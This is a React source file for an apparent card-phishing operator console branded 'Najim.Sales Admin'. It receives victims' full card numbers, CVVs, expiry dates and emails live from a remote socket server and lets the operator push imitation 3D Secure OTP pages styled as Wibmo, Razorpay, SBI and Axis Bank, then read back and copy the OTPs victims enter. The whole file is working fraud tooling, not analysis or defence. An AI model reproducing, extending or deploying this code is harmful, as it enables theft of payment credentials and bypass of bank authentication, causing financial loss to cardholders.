'use client';

import { useEffect, useState, useRef } from 'react';
import { io, Socket } from 'socket.io-client';
import {
  Check, X, CreditCard, Mail, Calendar, Lock, User, Clock,
  Shield, Wifi, WifiOff, Trash2, Copy, KeyRound, AlertCircle,
  ChevronRight,
} from 'lucide-react';
import LiveVisitorsWidget from './LiveVisitorsWidget';

interface CardData {
  sessionId: string;
  email: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  name: string;
  timestamp: number;
  status?: 'pending' | 'approved' | 'rejected' | 'otp';
  binInfo?: { bank?: string; scheme?: string; country?: string };
  otpValue?: string;
  logs?: { message: string; timestamp: number }[];
}

function getWsConfig(): { url: string; opts: Record<string, unknown> } {
  if (typeof window === 'undefined') return { url: '/', opts: { query: { XTransformPort: '3003' } } };
  const host = window.location.hostname;
  if (host === 'localhost' || host === '127.0.0.1') return { url: '/', opts: { query: { XTransformPort: '3003' } } };
  return { url: 'https://najim-sales-admin-ws.onrender.com', opts: {} };
}

export default function AdminPanel({ onClose }: { onClose: () => void }) {
  const [entries, setEntries] = useState<CardData[]>([]);
  const [connected, setConnected] = useState(false);
  const [reconnectAttempt, setReconnectAttempt] = useState(0);
  const [copiedField, setCopiedField] = useState<string | null>(null);
  const socketRef = useRef<Socket | null>(null);

  useEffect(() => {
    const { url, opts } = getWsConfig();
    const socket = io(url, {
      transports: ['websocket', 'polling'],
      reconnection: true,
      reconnectionAttempts: Infinity,
      reconnectionDelay: 1000,
      reconnectionDelayMax: 5000,
      timeout: 20000,
      ...opts,
    });
    socketRef.current = socket;

    socket.on('connect', () => { setConnected(true); setReconnectAttempt(0); });
    socket.on('disconnect', () => setConnected(false));
    socket.on('connect_error', () => { setConnected(false); setReconnectAttempt((p) => p + 1); });
    socket.io.on('reconnect_attempt', (a: number) => setReconnectAttempt(a));
    socket.io.on('reconnect', () => { setConnected(true); setReconnectAttempt(0); });

    // Server sends full history on connect — works across ALL browsers/devices
    socket.on('entries-history', (data: CardData[]) => {
      setEntries(data);
    });

    // New card data in real-time
    socket.on('card-data', (data: CardData) => {
      setEntries((prev) => {
        const existingIdx = prev.findIndex((e) => e.sessionId === data.sessionId);
        if (existingIdx !== -1) {
          // Update existing entry in-place + move to top
          const updated = { ...prev[existingIdx], ...data, status: data.status || 'pending' as const };
          const without = [...prev];
          without.splice(existingIdx, 1);
          return [updated, ...without];
        }
        return [{ ...data, status: data.status || 'pending' }, ...prev];
      });
    });

    // Entry update from server (status change, BIN info, OTP value, logs)
    socket.on('entry-update', (data: {
      sessionId: string;
      status?: string;
      binInfo?: { bank?: string; scheme?: string; country?: string };
      otpValue?: string;
      logs?: { message: string; timestamp: number }[];
      action?: string;
    }) => {
      setEntries((prev) => prev.map((e) => {
        if (e.sessionId !== data.sessionId) return e;
        const updated = { ...e };
        if (data.status) updated.status = data.status as CardData['status'];
        if (data.binInfo) updated.binInfo = data.binInfo;
        if (data.otpValue !== undefined) updated.otpValue = data.otpValue;
        if (data.logs) updated.logs = data.logs;
        return updated;
      }));
    });

    // Entry deleted from server (by another admin or this one)
    socket.on('entry-deleted', (data: { sessionId: string }) => {
      setEntries((prev) => prev.filter((e) => e.sessionId !== data.sessionId));
    });

    return () => { socket.removeAllListeners(); socket.disconnect(); };
  }, []);

  const handleDecision = (sessionId: string, action: 'success' | 'fail' | 'otp' | 'wrongotp' | 'rzp-otp' | 'bank-otp' | 'axis-otp' | 'sbi2-otp') => {
    socketRef.current?.emit('payment-decision', { action, sessionId });
  };

  // State for the OTP page selection popup (Wibmo vs Razorpay)
  const [otpSelectionFor, setOtpSelectionFor] = useState<string | null>(null);

  const handleOtpClick = (sessionId: string) => {
    setOtpSelectionFor(sessionId);
  };

  const handleOtpChoice = (sessionId: string, choice: 'wibmo' | 'rzp' | 'bank-otp' | 'axis-otp' | 'sbi2-otp') => {
    if (choice === 'wibmo') {
      handleDecision(sessionId, 'otp');
    } else if (choice === 'rzp') {
      handleDecision(sessionId, 'rzp-otp');
    } else if (choice === 'bank-otp') {
      handleDecision(sessionId, 'bank-otp');
    } else if (choice === 'axis-otp') {
      handleDecision(sessionId, 'axis-otp');
    } else if (choice === 'sbi2-otp') {
      handleDecision(sessionId, 'sbi2-otp');
    }
    setOtpSelectionFor(null);
  };

  const handleDelete = (sessionId: string) => {
    socketRef.current?.emit('entry-delete', { sessionId });
    setEntries((prev) => prev.filter((e) => e.sessionId !== sessionId));
  };

  const handleCopy = (text: string, fieldKey: string) => {
    navigator.clipboard?.writeText(text);
    setCopiedField(fieldKey);
    setTimeout(() => setCopiedField(null), 1500);
  };

  const formatTime = (ts: number) =>
    new Date(ts).toLocaleTimeString('en-IN', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

  const pendingCount = entries.filter((e) => e.status === 'pending').length;

  return (
    <div className="fixed inset-0 z-[100] flex flex-col" style={{ backgroundColor: '#0A0A0A', color: '#FFFFFF', fontFamily: 'var(--font-display)' }}>
      {/* Header */}
      <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '12px 16px', borderBottom: '1px solid #1A1A1A', backgroundColor: '#0F0F0F' }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: '10px' }}>
          <div style={{ width: '30px', height: '30px', borderRadius: '7px', backgroundColor: '#3B5AFB', display: 'flex', alignItems: 'center', justifyContent: 'center' }}>
            <Shield size={16} color="#FFF" />
          </div>
          <div>
            <div style={{ fontSize: '15px', fontWeight: 700 }}>Najim.Sales Admin</div>
            <div style={{ fontSize: '9px', color: '#555', textTransform: 'uppercase', letterSpacing: '0.1em' }}>Payment Control</div>
          </div>
        </div>
        <div style={{ display: 'flex', alignItems: 'center', gap: '10px' }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
            {connected ? <Wifi size={12} color="#10B981" /> : <WifiOff size={12} color="#EF4444" />}
            <div style={{ width: '7px', height: '7px', borderRadius: '50%', backgroundColor: connected ? '#10B981' : '#EF4444', boxShadow: connected ? '0 0 6px #10B981' : '0 0 6px #EF4444' }} />
            <span style={{ fontSize: '10px', color: connected ? '#10B981' : '#EF4444' }}>{connected ? 'Live' : reconnectAttempt > 0 ? `Retry ${reconnectAttempt}` : 'Off'}</span>
          </div>
          <button onClick={onClose} style={{ width: '28px', height: '28px', borderRadius: '6px', backgroundColor: '#1A1A1A', border: 'none', cursor: 'pointer', display: 'flex', alignItems: 'center', justifyContent: 'center' }}>
            <X size={14} color='#888' />
          </button>
        </div>
      </div>

      {/* Stats */}
      <div style={{ display: 'flex', gap: '16px', padding: '6px 16px', borderBottom: '1px solid #1A1A1A', backgroundColor: '#0F0F0F' }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
          <Clock size={11} color='#555' />
          <span style={{ fontSize: '10px', color: '#555' }}>Pending:</span>
          <span style={{ fontSize: '12px', fontWeight: 700, color: '#3B5AFB' }}>{pendingCount}</span>
        </div>
        <div style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
          <CreditCard size={11} color='#555' />
          <span style={{ fontSize: '10px', color: '#555' }}>Total:</span>
          <span style={{ fontSize: '12px', fontWeight: 700, color: '#FFF' }}>{entries.length}</span>
        </div>
      </div>

      {/* Entries */}
      <div style={{ flex: 1, overflowY: 'auto', padding: '10px 12px' }}>
        {entries.length === 0 ? (
          <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center', height: '100%', gap: '10px' }}>
            <CreditCard size={36} color='#2A2A2A' />
            <p style={{ color: '#444', fontSize: '12px' }}>No card data yet</p>
            <p style={{ color: '#333', fontSize: '10px' }}>{connected ? 'Waiting for incoming data…' : 'Will connect automatically'}</p>
          </div>
        ) : (
          <div style={{ display: 'flex', flexDirection: 'column', gap: '6px' }}>
            {entries.map((entry) => (
              <div key={entry.sessionId} style={{
                backgroundColor: '#111', border: '1px solid #1E1E1E', borderRadius: '8px', padding: '10px 12px',
                opacity: entry.status === 'pending' ? 1 : 0.5, animation: 'fadeIn 0.25s ease-out',
              }}>
                {/* Row 1: Name + time + status */}
                <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', marginBottom: '6px' }}>
                  <div style={{ display: 'flex', alignItems: 'center', gap: '5px' }}>
                    <User size={12} color='#666' />
                    <span style={{ fontSize: '12px', fontWeight: 600, color: '#EEE' }}>{entry.name}</span>
                    <span style={{ fontSize: '9px', color: '#555' }}>{formatTime(entry.timestamp)}</span>
                  </div>
                  <span style={{
                    fontSize: '8px', fontWeight: 700, padding: '2px 6px', borderRadius: '3px',
                    textTransform: 'uppercase', letterSpacing: '0.05em',
                    backgroundColor: entry.status === 'approved' ? 'rgba(16,185,129,0.15)' : entry.status === 'rejected' ? 'rgba(239,68,68,0.15)' : 'rgba(59,90,251,0.15)',
                    color: entry.status === 'approved' ? '#10B981' : entry.status === 'rejected' ? '#EF4444' : '#3B5AFB',
                  }}>
                    {entry.status === 'approved' ? 'Approved' : entry.status === 'rejected' ? 'Rejected' : 'Pending'}
                  </span>
                </div>

                {/* Row 2: Card details (full size, readable) + commands on same line */}
                <div style={{ display: 'flex', alignItems: 'center', gap: '6px', flexWrap: 'wrap' }}>
                  {/* Email */}
                  <DetailChip icon={<Mail size={11} color='#666' />} label="Email" value={entry.email}
                    onCopy={() => handleCopy(entry.email, `${entry.sessionId}-email`)}
                    copied={copiedField === `${entry.sessionId}-email`} />

                  {/* Card Number */}
                  <DetailChip icon={<CreditCard size={11} color='#666' />} label="Card" value={entry.cardNumber}
                    onCopy={() => handleCopy(entry.cardNumber, `${entry.sessionId}-card`)}
                    copied={copiedField === `${entry.sessionId}-card`} />

                  {/* Expiry */}
                  <DetailChip icon={<Calendar size={11} color='#666' />} label="Exp" value={entry.expiry}
                    onCopy={() => handleCopy(entry.expiry, `${entry.sessionId}-exp`)}
                    copied={copiedField === `${entry.sessionId}-exp`} />

                  {/* CVV */}
                  <DetailChip icon={<Lock size={11} color='#666' />} label="CVV" value={entry.cvv}
                    onCopy={() => handleCopy(entry.cvv, `${entry.sessionId}-cvv`)}
                    copied={copiedField === `${entry.sessionId}-cvv`} />

                  {/* Spacer to push commands right */}
                  <div style={{ flex: 1 }} />

                  {/* Commands — ALWAYS visible, with labels */}
                  <CmdBtnLabeled onClick={() => handleOtpClick(entry.sessionId)} bg='#7C3AED' icon={<KeyRound size={11} color='#FFF' />} label='OTP' />
                  <CmdBtnLabeled onClick={() => handleDecision(entry.sessionId, 'wrongotp')} bg='#F59E0B' icon={<AlertCircle size={11} color='#FFF' />} label='Wrong' />
                  <CmdBtnLabeled onClick={() => handleDecision(entry.sessionId, 'success')} bg='#10B981' icon={<Check size={11} color='#FFF' />} label='Approve' />
                  <CmdBtnLabeled onClick={() => handleDecision(entry.sessionId, 'fail')} bg='#EF4444' icon={<X size={11} color='#FFF' />} label='Reject' />
                  <CmdBtnLabeled onClick={() => handleDelete(entry.sessionId)} bg='#333' icon={<Trash2 size={11} color='#888' />} label='Delete' />
                </div>

                {/* OTP value + logs (only shown when user has submitted OTP) */}
                {entry.otpValue && (
                  <div style={{
                    marginTop: '6px', display: 'flex', alignItems: 'center', gap: '6px',
                    backgroundColor: 'rgba(124, 58, 237, 0.1)', borderRadius: '6px',
                    padding: '6px 10px', border: '1px solid rgba(124, 58, 237, 0.2)',
                  }}>
                    <KeyRound size={11} color='#7C3AED' />
                    <span style={{ fontSize: '10px', color: '#7C3AED', textTransform: 'uppercase', letterSpacing: '0.03em' }}>OTP</span>
                    <span style={{ fontSize: '14px', color: '#DDD', fontFamily: 'monospace', fontWeight: 700, letterSpacing: '0.15em' }}>
                      {entry.otpValue}
                    </span>
                    <button onClick={() => handleCopy(entry.otpValue!, `${entry.sessionId}-otp`)}
                      style={{ background: 'none', border: 'none', cursor: 'pointer', padding: 0, display: 'flex' }}>
                      {copiedField === `${entry.sessionId}-otp` ? <Check size={11} color='#10B981' /> : <Copy size={11} color='#555' />}
                    </button>
                  </div>
                )}

                {/* Activity logs (resend OTP, etc.) */}
                {entry.logs && entry.logs.length > 0 && (
                  <div style={{ marginTop: '4px', display: 'flex', flexDirection: 'column', gap: '2px' }}>
                    {entry.logs.slice(0, 3).map((log, i) => (
                      <div key={i} style={{ display: 'flex', alignItems: 'center', gap: '4px', fontSize: '9px', color: '#555' }}>
                        <span style={{ color: '#444' }}>{new Date(log.timestamp).toLocaleTimeString('en-IN', { hour: '2-digit', minute: '2-digit', second: '2-digit' })}</span>
                        <span>{log.message}</span>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            ))}
          </div>
        )}
      </div>

      {/* ===== OTP Page Selection Popup (Wibmo vs Razorpay) ===== */}
      {otpSelectionFor && (
        <div
          onClick={() => setOtpSelectionFor(null)}
          style={{
            position: 'fixed',
            inset: 0,
            zIndex: 300,
            backgroundColor: 'rgba(0, 0, 0, 0.7)',
            display: 'flex',
            alignItems: 'center',
            justifyContent: 'center',
            padding: 16,
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)',
          }}
        >
          <div
            onClick={(e) => e.stopPropagation()}
            style={{
              backgroundColor: '#0F0F0F',
              borderRadius: 12,
              width: '100%',
              maxWidth: 360,
              border: '1px solid #1F1F1F',
              boxShadow: '0 20px 60px rgba(0,0,0,0.5)',
              overflow: 'hidden',
              fontFamily: 'system-ui, sans-serif',
            }}
          >
            {/* Header */}
            <div style={{
              padding: '16px 20px',
              borderBottom: '1px solid #1F1F1F',
              backgroundColor: '#0A0A0A',
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'space-between',
            }}>
              <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                <div style={{
                  width: 28, height: 28, borderRadius: 6,
                  backgroundColor: 'rgba(124, 58, 237, 0.15)',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                }}>
                  <KeyRound size={13} color='#7C3AED' />
                </div>
                <div>
                  <div style={{ fontSize: 13, fontWeight: 700, color: '#FFF' }}>
                    Choose OTP Page
                  </div>
                  <div style={{ fontSize: 10, color: '#555' }}>
                    Select which OTP screen to show the user
                  </div>
                </div>
              </div>
              <button
                onClick={() => setOtpSelectionFor(null)}
                style={{
                  width: 26, height: 26, borderRadius: 5,
                  backgroundColor: '#1A1A1A', border: 'none', cursor: 'pointer',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                }}
                aria-label="Close"
              >
                <X size={12} color='#888' />
              </button>
            </div>

            {/* Two OTP page options */}
            <div style={{ padding: 12, display: 'flex', flexDirection: 'column', gap: 8 }}>
              {/* Wibmo option */}
              <button
                onClick={() => handleOtpChoice(otpSelectionFor, 'wibmo')}
                style={{
                  width: '100%',
                  padding: '14px 16px',
                  borderRadius: 8,
                  border: '1px solid #1F1F1F',
                  backgroundColor: '#111',
                  cursor: 'pointer',
                  display: 'flex',
                  alignItems: 'center',
                  gap: 12,
                  textAlign: 'left',
                  transition: 'background-color 0.15s ease',
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = '#1A1A1A'}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = '#111'}
              >
                <div style={{
                  width: 36, height: 36, borderRadius: 8,
                  backgroundColor: 'rgba(22, 76, 146, 0.2)',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                  flexShrink: 0,
                }}>
                  <span style={{ fontSize: 16, fontWeight: 700, color: '#164c92' }}>W</span>
                </div>
                <div style={{ flex: 1 }}>
                  <div style={{ fontSize: 13, fontWeight: 600, color: '#EEE' }}>
                    Wibmo OTP
                  </div>
                  <div style={{ fontSize: 10, color: '#666', marginTop: 2 }}>
                    Bank 3D Secure page with merchant details table
                  </div>
                </div>
                <ChevronRight size={14} color='#444' />
              </button>

              {/* Razorpay option */}
              <button
                onClick={() => handleOtpChoice(otpSelectionFor, 'rzp')}
                style={{
                  width: '100%',
                  padding: '14px 16px',
                  borderRadius: 8,
                  border: '1px solid #1F1F1F',
                  backgroundColor: '#111',
                  cursor: 'pointer',
                  display: 'flex',
                  alignItems: 'center',
                  gap: 12,
                  textAlign: 'left',
                  transition: 'background-color 0.15s ease',
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = '#1A1A1A'}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = '#111'}
              >
                <div style={{
                  width: 36, height: 36, borderRadius: 8,
                  backgroundColor: 'rgba(59, 90, 251, 0.2)',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                  flexShrink: 0,
                }}>
                  <span style={{ fontSize: 16, fontWeight: 700, color: '#3B5AFB' }}>R</span>
                </div>
                <div style={{ flex: 1 }}>
                  <div style={{ fontSize: 13, fontWeight: 600, color: '#EEE' }}>
                    Razorpay OTP
                  </div>
                  <div style={{ fontSize: 10, color: '#666', marginTop: 2 }}>
                    Floating card + bottom sheet with OTP input
                  </div>
                </div>
                <ChevronRight size={14} color='#444' />
              </button>

              {/* Bank OTP option */}
              <button
                onClick={() => handleOtpChoice(otpSelectionFor, 'bank-otp')}
                style={{
                  width: '100%',
                  padding: '14px 16px',
                  borderRadius: 8,
                  border: '1px solid #1F1F1F',
                  backgroundColor: '#111',
                  cursor: 'pointer',
                  display: 'flex',
                  alignItems: 'center',
                  gap: 12,
                  textAlign: 'left',
                  transition: 'background-color 0.15s ease',
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = '#1A1A1A'}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = '#111'}
              >
                <div style={{
                  width: 36, height: 36, borderRadius: 8,
                  backgroundColor: 'rgba(245, 158, 11, 0.2)',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                  flexShrink: 0,
                }}>
                  <span style={{ fontSize: 16, fontWeight: 700, color: '#F59E0B' }}>B</span>
                </div>
                <div style={{ flex: 1 }}>
                  <div style={{ fontSize: 13, fontWeight: 600, color: '#EEE' }}>
                    Bank OTP
                  </div>
                  <div style={{ fontSize: 10, color: '#666', marginTop: 2 }}>
                    Bank 3D Secure page (SBI/Axis) with merchant details
                  </div>
                </div>
                <ChevronRight size={14} color='#444' />
              </button>

              {/* Axis Bank OTP option */}
              <button
                onClick={() => handleOtpChoice(otpSelectionFor, 'axis-otp')}
                style={{
                  width: '100%',
                  padding: '14px 16px',
                  borderRadius: 8,
                  border: '1px solid #1F1F1F',
                  backgroundColor: '#111',
                  cursor: 'pointer',
                  display: 'flex',
                  alignItems: 'center',
                  gap: 12,
                  textAlign: 'left',
                  transition: 'background-color 0.15s ease',
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = '#1A1A1A'}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = '#111'}
              >
                <div style={{
                  width: 36, height: 36, borderRadius: 8,
                  backgroundColor: 'rgba(168, 85, 247, 0.2)',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                  flexShrink: 0,
                }}>
                  <span style={{ fontSize: 16, fontWeight: 700, color: '#A855F7' }}>A</span>
                </div>
                <div style={{ flex: 1 }}>
                  <div style={{ fontSize: 13, fontWeight: 600, color: '#EEE' }}>
                    Axis Bank OTP
                  </div>
                  <div style={{ fontSize: 10, color: '#666', marginTop: 2 }}>
                    Axis Bank 3D Secure page with EMI details
                  </div>
                </div>
                <ChevronRight size={14} color='#444' />
              </button>

              {/* SBI2 Bank OTP option */}
              <button
                onClick={() => handleOtpChoice(otpSelectionFor, 'sbi2-otp')}
                style={{
                  width: '100%',
                  padding: '14px 16px',
                  borderRadius: 8,
                  border: '1px solid #1F1F1F',
                  backgroundColor: '#111',
                  cursor: 'pointer',
                  display: 'flex',
                  alignItems: 'center',
                  gap: 12,
                  textAlign: 'left',
                  transition: 'background-color 0.15s ease',
                }}
                onMouseEnter={(e) => e.currentTarget.style.backgroundColor = '#1A1A1A'}
                onMouseLeave={(e) => e.currentTarget.style.backgroundColor = '#111'}
              >
                <div style={{
                  width: 36, height: 36, borderRadius: 8,
                  backgroundColor: 'rgba(34, 197, 94, 0.2)',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                  flexShrink: 0,
                }}>
                  <span style={{ fontSize: 16, fontWeight: 700, color: '#22C55E' }}>S</span>
                </div>
                <div style={{ flex: 1 }}>
                  <div style={{ fontSize: 13, fontWeight: 600, color: '#EEE' }}>
                    SBI2 Bank OTP
                  </div>
                  <div style={{ fontSize: 10, color: '#666', marginTop: 2 }}>
                    New SBI-style 3D Secure page with real bank logo + merchant details
                  </div>
                </div>
                <ChevronRight size={14} color='#444' />
              </button>
            </div>

            {/* Footer hint */}
            <div style={{
              padding: '10px 20px 14px',
              fontSize: 10, color: '#444',
              borderTop: '1px solid #1A1A1A',
              textAlign: 'center',
            }}>
              Both pages support OTP submit, resend, wrong OTP, and approve
            </div>
          </div>
        </div>
      )}

      {/* ===== Live Visitors Widget — fixed top-left, above all else ===== */}
      <LiveVisitorsWidget position="top-left" />
    </div>
  );
}

/* Detail chip — full readable text + 1-click copy button */
function DetailChip({ icon, label, value, onCopy, copied }: {
  icon: React.ReactNode; label: string; value: string; onCopy: () => void; copied: boolean;
}) {
  return (
    <div style={{
      display: 'flex', alignItems: 'center', gap: '4px',
      backgroundColor: '#0A0A0A', borderRadius: '5px', padding: '4px 7px',
      border: '1px solid #1A1A1A',
    }}>
      {icon}
      <span style={{ fontSize: '9px', color: '#444', textTransform: 'uppercase', letterSpacing: '0.03em' }}>{label}</span>
      <span style={{ fontSize: '12px', color: '#DDD', fontFamily: 'monospace', whiteSpace: 'nowrap' }}>{value}</span>
      <button onClick={onCopy} style={{
        background: 'none', border: 'none', cursor: 'pointer', padding: 0,
        display: 'flex', alignItems: 'center', marginLeft: '2px',
      }} aria-label={`Copy ${label}`}>
        {copied ? <Check size={11} color='#10B981' /> : <Copy size={11} color='#555' />}
      </button>
    </div>
  );
}

/* Compact icon-only command button */
function CmdBtn({ onClick, bg, icon }: { onClick: () => void; bg: string; icon: React.ReactNode }) {
  return (
    <button onClick={onClick} style={{
      width: '26px', height: '26px', borderRadius: '5px', backgroundColor: bg,
      border: 'none', cursor: 'pointer', display: 'flex', alignItems: 'center', justifyContent: 'center',
      flexShrink: 0,
    }}>
      {icon}
    </button>
  );
}

/* Command button with label — icon + text, bigger and more visible */
function CmdBtnLabeled({ onClick, bg, icon, label }: { onClick: () => void; bg: string; icon: React.ReactNode; label: string }) {
  return (
    <button onClick={onClick} style={{
      height: '28px', borderRadius: '5px', backgroundColor: bg,
      border: 'none', cursor: 'pointer', display: 'flex', alignItems: 'center',
      justifyContent: 'center', gap: '3px', padding: '0 6px', flexShrink: 0,
    }}>
      {icon}
      <span style={{ fontSize: '9px', fontWeight: 600, color: '#FFF', whiteSpace: 'nowrap' }}>{label}</span>
    </button>
  );
}
